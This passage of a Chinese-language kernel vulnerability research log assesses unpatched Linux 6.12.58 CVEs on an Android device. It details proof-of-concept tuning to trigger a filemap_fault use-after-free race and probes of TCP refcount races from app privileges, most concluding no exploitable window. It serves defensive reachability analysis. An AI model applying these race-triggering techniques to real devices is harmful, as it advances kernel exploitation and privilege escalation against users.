  `2 + len > 60` 就返回 NULL，所以 `len <= 58`。
- `memcpy(name, &params[2], len)` 访问 `params[2] .. params[59]`，正好在
  60 字节数组内；`name` 分配 `len + 1`，目标也足够。
- 另外还有 `len < 4` 的下限检查。

因此这条路径**没有栈越界读**，也不会泄露 response 结构之后的栈内容。

### 21.3 之前错误的原因

上一轮把 `len` 误写成 `response.rap.params[0]`，并且漏看了
`2 + len > sizeof(response.rap.params)` 检查；按那个写法 len 可到 255，
才会越过 60 字节 params 数组。实际实现使用 `params[1]` 并显式限制了
`len <= 58`，所以假设不成立。

### 21.4 影响与状态

- **Unifying / DJ name-length 栈越界读候选撤回**；不需要再为这条泄露去
  emulate fake Unifying receiver / DJ 子设备。
- hidpp fake-device 信任面剩下的两个已确认问题：
  1. CVE-2026-99313：同线程 response 槽竞态（第 18/19 节），真实但无
     可证明的写/控制流原语；
  2. G920 FF `effect_ids[-1]` 堆下溢（第 20 节），真实但被
     `hid_is_usb()`（`ll_driver == &usb_hid_driver`）阻断，需要真实/可
     编程 USB HID 设备或研究用内核补丁。
- 本节的结论基于 6.12.58 的源码；如果厂商内核对这个函数做了自定义修改，
  才需要再通过 DJ 路径做运行时验证。当前没有证据表明该检查被移除。
- 下一步优先级回到 99730 / 99676，或等待 USB 硬件验证 FF 下溢。

（本节更正了第 19.4 / 19.6 / 20.5 节中关于 Unifying 名字长度的表述。）

---

## 22. 优先级回到 99730 / 99676：修复确认与首轮 filemap race

### 22.1 CVE-2026-99730：本机修复确认缺失

修复 commit `8500faaa`（上游 `97156a6c`）日期 **2026-10-31**；本机内核
构建日期 **2026-10-22**，SPL 2026-10-01，因此该修复不可能在运行内核中。

6.12.58 的 `mm/filemap.c` 仍是易受攻击版本：

```c
static int lock_folio_maybe_drop_mmap(struct vm_fault *vmf, struct folio *folio,
				     struct file **fpin)
{
	if (folio_trylock(folio))
		return 1;
	if (vmf->flags & FAULT_FLAG_RETRY_NOWAIT)
		return 0;
	*fpin = maybe_unlock_mmap_for_io(vmf, *fpin);
	if (vmf->flags & FAULT_FLAG_KILLABLE) {
		if (__folio_lock_killable(folio)) {
			if (*fpin == NULL)
				release_fault_lock(vmf);   /* 漏洞点 */
			return 0;
		}
	} else
		__folio_lock(folio);
	return 1;
}
```

`out_retry` 仍是先释放 fault lock、再 `filemap_invalidate_unlock_shared`：

```c
out_retry:
	if (!IS_ERR(folio))
		folio_put(folio);
	if (mapping_locked)
		filemap_invalidate_unlock_shared(mapping);
	if (fpin)
		fput(fpin);
	return ret | VM_FAULT_RETRY;
```

触发条件：**retried fault**（`FAULT_FLAG_TRIED`）且 `FAULT_FLAG_KILLABLE`，
目标 folio 被别的执行流锁住，`fpin == NULL`（`maybe_unlock_mmap_for_io`
在 TRIED 时不再 pin file），fatal SIGKILL 打断
`__folio_lock_killable`；`release_fault_lock` 先放掉 mmap/VMA lock，另一个
线程的 munmap 释放最后一个 file ref、inode/mapping 被回收，随后
`filemap_invalidate_unlock_shared(mapping)` 写已释放的内存。

### 22.2 首轮 PoC 与 trace

PoC：`<workspace>/reach/fmap_race.c`
（二进制 `/data/local/tmp/fmap_race`）。

- 在 `/data/local/tmp` 建文件、写页、fsync、`POSIX_FADV_DONTNEED` 丢
  page cache、mmap、unlink、close；
- fault 线程读映射触发缺页；munmap 线程在设定延迟后 munmap；主线程在
  设定延迟后 `tgkill(fault_tid, SIGKILL)`；
- parent fork 多次尝试，每次杀一个 child，避免把 shell 带走。

实测：200 次尝试（kill delay 20–170µs，munmap delay 0）全部 SIGKILL，
无 oops、无 UAF 报告。

kprobe trace（`filemap_fault` entry 的 `vmf->flags`，偏移 0x28）：

- 普通 fault flags `0x1b54`/`0x1a54`（VMA_LOCK|USER|KILLABLE|ALLOW_RETRY 等），
  返回 `0x200` = `VM_FAULT_LOCKED`；
- 大 fault 路径出现 `ret=0x404` = `VM_FAULT_RETRY|VM_FAULT_MAJOR`；
- fault handler 确实重试，第二次 `filemap_fault` entry flags
  `0xa74`（含 `FAULT_FLAG_TRIED`，无 VMA_LOCK）：TRIED 路径成立；
- 但本次 trace 中 `__folio_lock_killable` / `release_fault_lock` 的 kprobe
  均 0 命中。这两个函数在本机 LTO 构建中很可能被内联到调用点，kprobe 不
  触发，因此不能据此断定没有等待；但至少第二轮 fault 大多以
  `VM_FAULT_LOCKED` 完成，说明 folio trylock 通常成功。

**首轮结论**：缺页重试路径（TRIED）能走到，但还没有制造出“第二次尝试时
folio 仍被锁住、SIGKILL 打断 killable wait”的关键窗口。需要引入一个
folio 锁持有者（writeback / truncate / 另一个 fault），并把 SIGKILL 和
munmap 的时序放在第一轮 retry 之后、第二轮 trylock 之前；同时 munmap
必须等到第二轮持有 VMA lock 后再释放最后一个 file ref。

### 22.3 CVE-2026-99676：本机修复确认缺失

修复 commit `52f5a5ab`（上游 `5b5d8f35`）日期 **2026-10-30**，同样晚于
本机内核构建 2026-10-22。

6.12.58 的 `inet_lookup_established()` 仍用 relaxed
`refcount_inc_not_zero()`；修复改为
`refcount_inc_not_zero_acquire()`，并在 `inet_twsk_purge()`、SYN cookie、
TFO、request migration、TIME_WAIT 路径引入 `refcount_set_release()`。
`refcount_inc_not_zero_acquire` 在本机 kallsyms 不存在（inline helper），
基础源码仍是旧实现。

触发面：App 可达的 TCP loopback；established lookup / TIME_WAIT purge 与
socket 发布/释放竞争；弱内存序下后续字段读取可先于 refcount 获取，导致
socket/request_sock/timewait_sock UAF。该 race 的窗口是内存序级别的，
比 99730 更难观察；尚未开始 PoC。

### 22.4 下一步

1. 99730：加 folio 锁持有者（`pwrite` 非驻留源 / fsync writeback /
   truncate），用 kprobe 记录第一轮 retry 和第二轮 TRIED 的时间，调
   kill/munmap 延迟；目标是在 `__folio_lock_killable` 内收到 SIGKILL，
   且 munmap 在 fault lock 释放后、invalidate_lock 解锁前拿到 VMA。
2. 99676：构造 TCP loopback 连接/关闭/TIME_WAIT 风暴，至少先确认
   `refcount_inc_not_zero_acquire` 修复缺失对应的 lookup 路径确实被高频
   执行；再考虑 UAF 检测。

测试后已恢复 `panic_on_oops=1`、`kptr_restrict=2`，关闭 tracing，删除
本轮 fm_entry/rel_lock/kill_ret/fm_ret kprobe。

### 22.5 99730 holder 尝试（续）

PoC v2：`<workspace>/reach/fmap_race2.c`
（二进制 `/data/local/tmp/fmap_race2`）。

holder 设计：

- 目标文件保持 unlink + mmap + 一个 fd；
- 另建 dst 文件并 mmap 成 MAP_SHARED，先写/fsync/fadvise，再在
  mmap 后 fadvise + madvise，使 dst 页不在 page cache；
- holder 线程对目标页执行 `pread(target_fd, dst_page, 4096, 0)`：
  `filemap_read()` 锁住目标 folio 后，`copy_to_user()` 落到 dst 文件映射，
  触发 dst 页 major fault；目标 folio 一直锁着，直到 dst I/O 完成；
- 先试 1 个 holder，再试 4 个 holder（dst 页按 id 分配，避免互撞）。

trace 结果：

- 目标 major fault 第一轮 `fm_entry flags=6740`，`fm_ret=0x404`
  （RETRY|MAJOR）；有 holder 时第一轮耗时约 **100–266µs**，说明第一轮
  确实在等目标 folio（holder 或 readahead 持有）；
- fault handler 立即重试，第二轮 `fm_entry flags=2676`
  （USER|TRIED|KILLABLE|ALLOW_RETRY），`fm_ret=0x200`（LOCKED），耗时
  **0–1µs**：第二轮 trylock 直接成功，没有进入 killable wait；
- holder 的 dst 页 fault 确实是 major（`ret=0x404`），但发生窗口在第二
  轮 trylock 之后/之前的不确定位置；4 个 holder 仍未抢在第二轮 trylock
  之前拿到目标 folio；
- `folio_wait_bit_killable` kprobe 0 命中（本机 LTO 很可能内联，不能据此
  断定没有 wait；但第二轮 0–1µs 的 LOCKED 说明确实没有等待）。

剩余 gap：第一轮 out_retry 解锁目标 folio 后，fault handler 在同一
线程/CPU 立即重试；holder 在另一个 CPU 被唤醒后，需要在第二轮 trylock
前的几微秒内抢到 folio。当前 4 个 holder 抢不过第二轮。下一步：

1. 增加 holder 数量（8/16）并把 holder 与 fault 线程做 CPU 亲和，
   让 holder 在 folio 的等待队列上更早被唤醒/自旋；
2. 用第二个 fault 线程持续踩同一页，形成稳定的 folio 等待者；
3. 或者让第二轮 fault 更慢（例如先制造 mmap_lock/VMA lock 竞争），
   给 holder 一个可赢的窗口；
4. 目标仍是：第二轮 `__folio_lock_killable` 内收到 SIGKILL，
   `fpin == NULL` 走 `release_fault_lock`，同时 munmap/close 在窗口内
   释放最后一个 file ref。

99676 本轮未开始；99730 的 holder 时序仍是主线。

测试后已恢复 `panic_on_oops=1`、`kptr_restrict=2`，关闭 tracing，
删除本轮 fm_entry/rel_lock/kill_ret/fm_ret kprobe。

### 22.6 多 holder + CPU 亲和

继续把 holder 增加到 **16 个**，并把 child 的线程绑定到 **CPU 1**
（`sched_setaffinity`），使 fault 线程在 folio wait 阻塞时，同 CPU 的
holder 有机会先拿到 folio。

- 100 次尝试（kill 600–1300µs，munmap 300µs，holder 100µs）：全部
  status 0 或 SIGKILL，无 oops；很多次 child 在 600µs kill 前已正常退出
  （fault 完成），说明 kill 窗口经常落在第二轮完成之后。
- 单次 trace：目标 major fault 第一轮 `ret=0x404`；第二轮
  `fm_entry flags=2676` → `fm_ret=0x200`（LOCKED），耗时仍只有约
  **2µs**；16 个 holder 的 dst 页 fault 确实是 major，但它们拿到目标
  folio 的时机仍晚于第二轮的 trylock。
- `folio_wait_bit_killable` kprobe 仍 0（内联，不能据此断定）；第二轮的
  2µs LOCKED 说明没有等 holder。

结论：单纯增加 holder 数量/同 CPU 亲和仍不够；第二轮 fault 在同一线程
里紧接着第一轮 unlock 重试，其 `filemap_get_folio + folio_trylock` 路径
比 holder 的 wake + `filemap_get_pages` 更快。

下一轮可试：

1. **truncate / hole-punch holder**：让 holder 在目标页上执行
   `fallocate(PUNCH_HOLE)`/truncate，truncate 路径会锁住 folio 并持有
   invalidate_lock，第二轮可能在 `filemap_get_folio`/trylock 处被迫等待；
2. **第二个 fault 线程**：让它与主 fault 同时踩同一页，作为 folio 的
   合法等待者，第一轮 unlock 后它可能先于主线程的第二轮拿到 folio；
3. **拖慢第二轮**：在第二轮前后制造 mmap_lock/VMA lock 竞争，给 holder
   一个可赢的窗口；
4. 仍以“第二轮 `__folio_lock_killable` 内收到 SIGKILL + 窗口内释放最后
   一个 file ref”为命中判据。

99676 仍未开始；99730 仍是主线。

测试后恢复 `panic_on_oops=1`、`kptr_restrict=2`，关闭 tracing，删除本轮
fm_entry/fm_ret/wait_kill/wait_ret kprobe。

### 22.7 hole-punch holder

在 16 holder + CPU1 的基础上又加了 **hole-punch holder**：

```c
fallocate(fd, FALLOC_FL_PUNCH_HOLE | FALLOC_FL_KEEP_SIZE, 0, 4096);
```

在 `punch_delay`（默认 150µs）后对目标页执行 punch hole。

- 100 次尝试（kill 400–1150µs，munmap 300µs，holder 100µs，
  punch 150µs）：**全部 status 0**（child 正常退出），无 oops。
- 说明 punch 把目标页打成 hole 后，fault 很快完成/返回零页，SIGKILL
  经常落在 fault 完成之后；没有形成“第二轮 folio killable wait”。
- 另外，punch 路径主要持有的是 `filemap_invalidate_lock`（exclusive），
  第二轮 `filemap_fault` 对 uptodate folio 的 trylock 路径并不取
  invalidate_lock；如果 punch 已把 folio 从 page cache 移除，第二轮走
  no-folio/invalidate_lock 路径，那是 **uninterruptible** 的
  `down_read`，不是漏洞要的 `__folio_lock_killable` 窗口。

结论：punch hole 不是合适的 holder 形态。下一步更可能需要：

1. **第二个 fault 线程**：与主 fault 同时踩同一页，作为 folio 的合法
   等待者，让主线程第一轮 unlock 后它先拿到 folio；
2. **让 holder 在目标 folio 上锁定但不移除页面**，且在第一轮 unlock
   后、第二轮 trylock 前抢到（当前 holder 的 wake + `filemap_get_pages`
   路径仍慢于第二轮）；
3. 拖慢第二轮（mmap_lock/VMA lock 竞争）或调整 kill 落在第二轮 wait 内。

99730 仍未命中；99676 未开始。

### 22.8 MADV_POPULATE_READ + RWF_NOWAIT + punch：路径已对上，窗口仍差

把 fault 触发改成 `madvise(MADV_POPULATE_READ)`：

- GUP `faultin_page_range()` 使用
  `FOLL_UNLOCKABLE | FOLL_MADV_POPULATE`，对应
  `FAULT_FLAG_ALLOW_RETRY | FAULT_FLAG_KILLABLE`；
- GUP retry 带 `FOLL_TRIED`，第二轮是 `FAULT_FLAG_TRIED | KILLABLE`。

trace 实测第二轮 flags：

- 第一轮：`flags=0x814`（ALLOW_RETRY|KILLABLE，无 USER），
  `ret=0x404`（RETRY|MAJOR）；
- 第二轮：`flags=0x834`（ALLOW_RETRY|KILLABLE|TRIED），`ret=0x200`
  （LOCKED），耗时仍约 **1µs**。

holder 改为 `preadv2(..., RWF_NOWAIT)` 的自旋 trylock，并把 fault 线程绑
CPU0、holder 绑 CPU1–7；再叠加 punch hole。100 次尝试结果混合
status 0/9，仍无 oops。

**关键认识**：漏洞的 UAF 是
`filemap_invalidate_unlock_shared(mapping)`，只有
`mapping_locked == true` 时才会执行；第二轮的 `filemap_fault` 只有
“folio 不 uptodate”或“page cache 无 folio（no-folio 路径）”才会
`mapping_locked=true`。普通第一轮/第二轮结束时 folio 已经 uptodate，
第二轮 `mapping_locked=false`；即使第二轮在 folio wait 中被 SIGKILL，
`out_retry` 也不会碰 invalidate_lock。

因此更可行的命中形态是 **第二轮 no-folio + holder 抢先建 folio**：

1. punch hole 先把目标 folio 从 page cache 移除；
2. 第二轮 `filemap_fault` 第一次 `filemap_get_folio` 返回无 folio；
3. holder 的 `preadv2` 在第二轮 `__filemap_get_folio(FGP_CREAT)` 之前
   创建并锁住新 folio；
4. 第二轮的 `FGP_CREAT` 拿到 holder 的 folio 后 trylock 失败，
   `__folio_lock_killable` 等待；
5. SIGKILL 打断，`fpin==NULL` → `release_fault_lock`；
6. 第二轮 `mapping_locked=true` → `filemap_invalidate_unlock_shared`；
7. munmap/close 在窗口内释放最后一个 file ref，invalidate_lock 写已
   释放的 mapping。

下一步：kprobe `filemap_invalidate_lock_shared`/`up_read` 观察第二轮是否
真的进入 `mapping_locked=true`，并沿 punch → holder 建 folio → 第二轮
FGP → SIGKILL → munmap 的时序调参。

本轮未命中；测试后恢复 `panic_on_oops=1`、`kptr_restrict=2`，关闭
tracing。

### 22.9 invalidate_lock 观测：第二轮没有进 mapping_locked

新增 `<workspace>/reach/fmap_race3.c`：

- fault：`madvise(MADV_POPULATE_READ)`；
- writer：对预先 fragment 的 8MB PROT_NONE 区域做 mprotect，持 mmap_lock
  写锁，拖住 madvise GUP 的第二轮 `mmap_read_lock`；
- drop：`posix_fadvise(POSIX_FADV_DONTNEED)`；
- holder：`readahead(fd, 0, 4096)`；
- munmap + SIGKILL。

用 kprobe 直接观测 `filemap_fault+0x460`/`+0x6c4`
（`filemap_invalidate_lock_shared` 的 `down_read`/`up_read` 调用点）：

- 单次尝试计数 **inv_down=1，inv_up=1**；
- 只有第一轮拿了 `mapping->invalidate_lock`；
- 第二轮 `filemap_fault` 找到的 folio 已 uptodate，`mapping_locked=false`，
  所以即使第二轮在 folio wait 中被 SIGKILL，也**不会**执行
  `filemap_invalidate_unlock_shared`。

这解释了为什么前面的 kill/munmap/风暴都没有 UAF。

另外 `POSIX_FADV_DONTNEED` 会跳过 mapped/dirty 的 folio；目标页在
madvise populate/第一轮后可能仍有映射或引用，drop 不一定把它从 page
cache 移除。

下一步修正：

1. drop 改为 `madvise(target_vma, MADV_DONTNEED)` + `posix_fadvise
   (DONTNEED)`，先清 PTE 再丢 page cache；
2. 或者 punch hole（但 hole 的 readahead 没有实际 I/O，folio 很快
   uptodate，不够）；
3. holder 的 readahead 要卡在第二轮 `filemap_fault` 之前、且 folio 仍
   `!uptodate`；
4. 用 inv_down/up 计数作为判据：第二轮必须再出现一次
   `filemap_fault+0x460` 的 down_read；然后再调 kill/munmap 的时序。

99730 仍未命中；99676 未开始。测试后恢复 `panic_on_oops=1`、
`kptr_restrict=2`，关闭 tracing。

### 22.10 第二轮 invalidate_lock 已出现；UAF 窗口还差“先 free 后 unlock”

把 drop 改成 `madvise(target_vma, MADV_DONTNEED)` +
`posix_fadvise(DONTNEED)`（先清 PTE 再丢 page cache）后，单次尝试的
`filemap_fault+0x460`/`+0x6c4` kprobe 计数出现 **inv_down=2,
inv_up=2**：

- 第一轮：拿/放 `mapping->invalidate_lock`；
- 第二轮：**也拿到了** invalidate_lock，说明第二轮走的是
  no-folio / !uptodate 路径，`mapping_locked=true`；
- 第二轮随后在 holder 的 folio 上进入 `__folio_lock_killable` 的窗口
  已经存在。

当前 kill/munmap 时序下仍无 oops。原因很可能是：第二轮
`release_fault_lock()` 之后到 `filemap_invalidate_unlock_shared()` 之间
只有几条指令；munmap 线程虽然已经在等 mmap_lock 写锁，但 VMA 释放、
`fput()`、`iput()`、inode evict、mapping 内存真正归还到 slab 需要更多
时间，up_read 通常先发生。

下一步：

1. 用 kprobe 同时记录第二轮的 `up_read` 和 inode evict/free
   （`evict_inode`/`destroy_inode`/`kmem_cache_free` 或
   `iput_final`），确认 mapping 是否在 up_read 前被释放；
2. 调整 munmap/close 的顺序和线程：让释放最后一个 file ref 的
   `fput/iput` 在同一个 munmap 线程里同步发生（unlink + close + munmap
   顺序），并尽量提前等待 mmap_lock；
3. 如果 inode evict 被推迟到 workqueue/task_work，考虑用一个更直接的
   文件系统/inode 释放路径，或把 kill 放到第二轮刚进 folio wait 的时刻；
4. 仍以“第二轮 up_read 落在 freed mapping”为判据。

目前 99730 已经从“第二轮根本不进 invalidate_lock”推进到“第二轮进了
invalidate_lock，且 folio wait 窗口存在”，剩下的是释放时序。
测试后恢复 `panic_on_oops=1`、`kptr_restrict=2`，关闭 tracing。

### 22.11 inode free vs up_read：free 被推迟到 up_read 之后

BTF 偏移：`address_space.invalidate_lock` 在 `+0x18`，
`inode.i_data` 在 `+0x188`，所以目标 inode =
`invalidate_lock_rwsem - 0x1a0`。

kprobe：

- `filemap_fault+0x6c4` 的 `up_read`（第二轮 invalidate_unlock）；
- `f2fs_evict_inode` / `destroy_inode` 入口；
- `kmem_cache_free` 的 ptr。

单次尝试结果：

- 第二轮 invalidate 的 down/up 能出现（部分尝试 inv_down/up=2）；
- 但 trace 窗口内 `f2fs_evict_inode` / `destroy_inode` **0 命中**；
- 大量 `kmem_cache_free`，没有目标 inode（rwsem-0x1a0）对应的释放；
- 说明目标文件的最后一个 file ref 释放 + inode evict 被推迟到
  task_work/workqueue，发生在本轮 trace 之后，也就晚于第二轮的
  `up_read`。

因此当前用户态 setup 下，释放路径总是慢于第二轮
`release_fault_lock → up_read`，UAF 窗口没有形成。

可选下一步：

1. 在 munmap 之前先 close fd，让 VMA 的 fput 成为最后一个引用，
   把 evict 尽量放进 munmap 线程；或在 fault 前就 close（用 dup 给
   holder/drop 用）；
2. 换一个 inode 释放更直接的 filesystem/inode（避免 workqueue 延迟），
   或使用进程 exit_mmap 的同步释放路径；
3. 用内核侧 fault injection/延迟（研究用）把第二轮 up_read 拖慢，验证
   mapping free 能在窗口内发生；
4. 如果这些都不成立，99730 可能只是一个极窄的内核窗口 race，用户态
   难以稳定命中；应把优先级转给 99676 或其他候选。

99730 的“第二轮进 invalidate_lock”已经确认；剩下的是释放时序。
99676 仍未开始。测试后恢复 `panic_on_oops=1`、`kptr_restrict=2`。

### 22.12 close-before-munmap：目标 inode evict 已确认，但仍晚于 up_read

把 munmap 线程改成先 `close(fd)` 再 `munmap()`（让 VMA 的 fput 成为
最后一个 file ref），并用 kprobe 记录：

- `filemap_fault+0x6c4` 的 `up_read`；
- `f2fs_evict_inode` 的 inode；
- 目标 inode = `invalidate_lock_rwsem - 0x1a0`。

单次尝试：

```
inv_down  rwsem=0xffffff802bb5e8b0  t=6498.666360
inv_up    rwsem=0xffffff802bb5e8b0  t=6498.666748
ev        f2fs_evict_inode inode=0xffffff802bb5e710  t=6498.667946
```

`0xffffff802bb5e710` 正是目标 inode（rwsem-0x1a0）。

- 目标 inode 的 evict 确实发生，并且在 munmap 线程里；
- 但它在第一轮 inv_up 之后约 **1.2ms** 才发生；
- 第二轮的 `up_read` 在 `release_fault_lock` 后几条指令就执行，远早于
  这个 evict；
- 这次尝试第二轮没有拿 invalidate_lock（部分尝试会拿），即使拿了，
  up_read 也会早于 inode evict。

也就是说，f2fs 的 inode 释放（evict 本身 + destroy_inode/内存归还）
相对于第二轮的 up_read 太慢；在 `/data`（f2fs）这条 App 可达路径上，
UAF 窗口没有形成。

结论：

- 99730 的第二轮 `mapping_locked=true` 路径已确认可达；
- 但要让 `filemap_invalidate_unlock_shared` 落在 freed mapping，需要
  inode/mapping 在 up_read 前释放；本机 f2fs 的 evict 约 ms 级，做不到；
- 可能可行的验证：用 ramfs/simple inode（需要 root mount，非 App 路径）
  让 inode 释放更快，或内核侧 fault injection 延迟第二轮 up_read；
- 对 App/shell 可达的 f2fs 路径，99730 目前不具备实际利用条件。

99676 仍未开始；99730 保持“第二轮路径可达、释放窗口未形成”的结论。

## 23. CVE-2026-99676 本机复核：应用侧写侧路径全部关闭（2026-11-23）

### 23.1 修复与本机门控

- 修复：`52f5a5ab318f`（上游 `5b5d8f351dd`），2026-10-30；本机内核
  `6.12.58-android16-6-g142ddad31e60`（构建 2026-10-22）不含该修复。
- 补丁只加内存序：`refcount_inc_not_zero_acquire()` 用于 IPv4/IPv6 的
  `__inet_lookup_established()` 与 `inet_twsk_purge()`；
  `refcount_set_release()` 用于 syncookie、TFO child、request 迁移与
  TIME_WAIT hashdance；`bpf_sk_assign()` 改用 acquire。
- 本机门控（此前 root 读取，本次源码复核）：
  - `CONFIG_SYN_COOKIES is not set`，`/proc/sys/net/ipv4/tcp_syncookies`
    不存在，syncookie 路径整段不编译；
  - `net.ipv4.tcp_fastopen = 1`，只有客户端位 0x1。服务端 TFO 需要基本位
    0x2（文档：additional features are only effective if the basic
    support are enabled），单靠 listener 的 `TCP_FASTOPEN` setsockopt
    不会启用 data-in-SYN 路径；
  - `tcp_migrate_req` 文档默认 0；`/system`、`/vendor`、`/product`、
    `/system_ext` 中未发现 init 脚本写该值；
  - `USER_NS=n`，app 无 `CAP_NET_ADMIN`/`CAP_BPF`，既不能改 sysctl，
    也不能挂 `BPF_SK_REUSEPORT_SELECT_OR_MIGRATE` 程序；
  - `inet_twsk_purge()` 需要 `CAP_SYS_ADMIN` 创建/销毁 netns。

### 23.2 每个改动点在 app 视角的可达性

| 改动点 | 写侧 refcount_set | app 可达性 |
|---|---|---|
| `syncookies.c: tcp_get_cookie_sock()` | 1 | 否，CONFIG 关闭 |
| `tcp_fastopen.c: tcp_fastopen_create_child()` | 2 | 否，服务端 TFO 位未开 |
| `reqsk_timer_handler()` 迁移分支 | 2+1 | 否，迁移门控 |
| `inet_csk_complete_hashdance()` 克隆分支 | 1 | 否，迁移门控 |
| `inet_csk_listen_stop()` 迁移分支 | 1 | 否，迁移门控 |
| `inet_twsk_hashdance_schedule()` | 3 | 是（TIME_WAIT），但既有 `smp_wmb()` 保留，release 属冗余加固 |
| `inet_twsk_purge()` | acquire | 否，需 root netns |
| `bpf_sk_assign()` | acquire | 否，无 BPF 权限 |
| `__inet_lookup_established()` IPv4/IPv6 | acquire | 是（所有 app TCP），但只是读侧二次校验的排序 |

### 23.3 迁移门控的代码证据

`inet_unhash()` 在 `sk->sk_state == TCP_LISTEN` 分支里调用
`reuseport_stop_listen_sock()`（`inet_hashtables.c:794`）。而
`tcp_set_state()` 先执行 `sk->sk_prot->unhash(sk)`，最后才
`inet_sk_state_store(sk, state)`（`tcp.c:2933`、`tcp.c:2948`），所以
unhash 时状态仍是 LISTEN。

`reuseport_stop_listen_sock()` 在 `sysctl_tcp_migrate_req == 0` 且没有
迁移型 BPF 程序时直接 `reuseport_detach_sock()`，把
`sk->sk_reuseport_cb` 置 NULL（`sock_reuseport.c:462-494`）。随后
`inet_csk_listen_stop()`、`reqsk_timer_handler()` 与 `tcp_v4_rcv()`
里的 `reuseport_migrate_sock()` 都读不到 reuse，返回 NULL，请求/子
socket 被 `inet_child_forget()` 或 `reqsk_queue_drop` 直接丢弃。

### 23.4 实测

测试身份：app `u:r:untrusted_app_27:s0`、uid 10301、groups 含 inet；
环回 bind/listen/connect 均可用。

**TCP 风暴**（`<workspace>/reach/tcp_99676`）：

- RST 关闭模式：20s、8 线程，184,345 次连接（normal 92,141 / tfo 92,197）；
- FIN 正常关闭模式（制造 TIME_WAIT）：20s、8 线程，113,226 次连接；
- 两次均无 panic、进程正常退出。TFO 客户端选项设置成功，但服务端
  TFO 位未开，实际走普通三次握手。

**reuseport 迁移探针**（`<workspace>/reach/tcp_migrate_probe`）：

- 3 个 `SO_REUSEPORT` 监听器同端口，只有第 3 个 accept/echo；240 个
  客户端同时 connect 并发送 PING；300µs 后关闭前两个：
  `fast_ok=97 fast_fail=136 other=7`，`accepted=echoed=97`。
- 对照（5s 后才关闭；A/B 上的客户端在 3s recv 超时后已退出）：
  `fast_ok=70 fast_fail=170`，`accepted=echoed=70`。
- 关闭瞬间只有存活监听器哈希份额内的连接成功；被关闭监听器上的连接
  没有任何一个被迁移接管。与 23.3 的“立即 detach”一致。
- 若 `tcp_migrate_req=1`，关闭者会被移入 closed 段，
  `reuseport_select_sock_by_hash()` 只在存活监听器中选，两个实验都会
  出现明显更高比例的成功连接；实测没有出现。

### 23.5 结论

- 从 app 出发，99676 补丁涉及的**写侧** relaxed `refcount_set` 全部被
  配置、SELinux 或权限门控关闭，只剩：
  1. `__inet_lookup_established()` 的读侧 acquire（所有 app TCP 可达）；
  2. TIME_WAIT hashdance 的 release（原 `smp_wmb()` 保留，冗余加固）。
- 读侧 acquire 缺失只会让查找后的二次校验（hash 链状态、四元组匹配）
  被重排到取引用之前；对象处于 RCU 读区内且成功取得的引用阻止释放，
  不构成 UAF。写侧“半初始化请求 socket 被取引用”的危险窗口在本机
  不可达。
- 因此 99676 对本机 app 不提供新的内存破坏或提权原语，记为阴性并关闭。
- 局限：约 08:32 的 reboot 后 root 丢失（`/system/bin/su` 不存在，
  Shizuku 未授权），本轮无法读 dmesg/tracefs，也无法把
  `tcp_migrate_req` 置 1 做正向对照；结论基于源码门控与用户态可观测
  行为。恢复 root 后可补一次正向对照（sysctl=1 时同一探针应接近全成功）。

## 24. 构建后 stable 批次复核（6.12.115–118）：新发现 CVE-2026-99288（2026-11-23）

### 24.1 数据来源

设备基线是 6.12.58（构建 2026-10-22），上游 stable 已到 6.12.118
（2026-11-17）。抓取 `ChangeLog-6.12.115`（10-30）、`.116`（11-06）、
`.117`（11-10）、`.118`（11-17），共 **2465 个 commit**，按
net/mm/fs 与安全关键词过滤，并对候选核对 6.12.58 源码中是否存在
对应脆弱代码。

新发现的核心项是 **CVE-2026-99288**（2026-11-10 发布，落在第 17 节
NVD 窗口 11-15..24 之外，此前未收录）。其余项或已在报告中（98432、
99477、99489/99490），或受配置/权限门控。

### 24.2 CVE-2026-99288：established lookup 未复核 unhashed

- 修复：`4e2b3ef19e0e`（6.12.117）。作者 Hyunwoo Kim，与 99676 是
  同一 series：本项是补丁 2，99676（`5b5d8f351dd`）是补丁 3。
- 改动：
  1. IPv4/IPv6 `__inet_lookup_established()` 在取到引用后，除了重做
     四元组匹配，还检查 `hlist_nulls_unhashed_lockless()`；未 hash 或
     不再匹配则 put 引用并 `goto begin` 重查；
  2. syncookie、TFO、request migration 失败路径把 `__reqsk_free()`
     改为 `reqsk_put()`，以释放瞬态 lookup 持有的引用（syncookie 路径
     在失败时 `reqsk_put(req); return NULL;`）。
- 漏洞机制：socket 缓存是 `SLAB_TYPESAFE_BY_RCU`，RCU 读者可能还拿
  着已释放对象的旧地址；该地址被新对象复用且四元组相同时，旧实现会
  对新对象取引用并返回，即使新对象的 nulls node 尚未 hash。
- 已证崩溃（commit 内 PoC）：新对象是 SYN cookie request socket，
  未 hash 且 `rsk_listener == NULL`；`tcp_v4_rcv()` 通过
  `req->rsk_listener` 读 `sk_state`，NULL 解引用（0x12），softirq 内
  oops → panic。

**本机可达性判定（app）**

- 6.12.58 源码确认**没有** unhashed 复核：本地 `inet_hashtables.c`
  的 `__inet_lookup_established()` 只有四元组复检（`goto begin`），
  IPv6 同构。设备构建早于上游提交（10-29/30），除非 vendor 另行
  backport，否则未打。
- 已证 PoC 不可用：它依赖 `CONFIG_SYN_COOKIES`，本机未编译；
  `tcp_syn_flood_action()` 在无该配置时 `want_cookie` 恒为 false。
- 普通 SYN 也不会产生 PoC 所需对象：`inet_reqsk_alloc()` 传入
  `attach_listener = !want_cookie = true`，`rsk_listener` 非空；且
  `reqsk_alloc()` 先把 `rsk_refcnt` 设为 **0**，直到
  `reqsk_queue_hash_req()` 才 `refcount_set(2+1)` 并立即插入 ehash
  （`tcp_input.c` 中 hash_add 在 `send_synack()` 之前）。未 hash 的
  普通 request refcount 为 0，stale lookup 的 `inc_not_zero` 会失败。
- TFO child（refcount 2）需要服务端 TFO 位 0x2，本机 sysctl=1；
  request migration 的 refcount 3/1 需要 `tcp_migrate_req=1` 或 BPF，
  本机为 0（23.3/23.4 已实测）。
- app 侧仅剩的“未 hash + 非零 refcount”对象：
  1. 新建 child socket：`sk_clone_lock()` 里 `refcount_set(newsk, 2)`
     （`sock.c:2501`），到 `tcp_v4_syn_recv_sock()` 末尾
     `inet_ehash_nolisten()` 之间未 hash，窗口包含路由、ca_ops、MSS、
     MD5 等初始化；
  2. TIME_WAIT：`inet_twsk_hashdance_schedule()` 的 refcount 3 set 到
     ehash 插入之间（窗口只有几条指令）。
  这两者没有公开崩溃复现；child 路径在 syn_recv_sock 内持有 socket
  锁，stale lookup 返回后包通常进 backlog，暂未找到内存破坏路径。

**结论**：CVE-2026-99288 与 99676 同族、本机修复缺失，但已证崩溃仅
限于 syncookie 路径；app 可达的 child/TIME_WAIT 变体只是理论窗口，
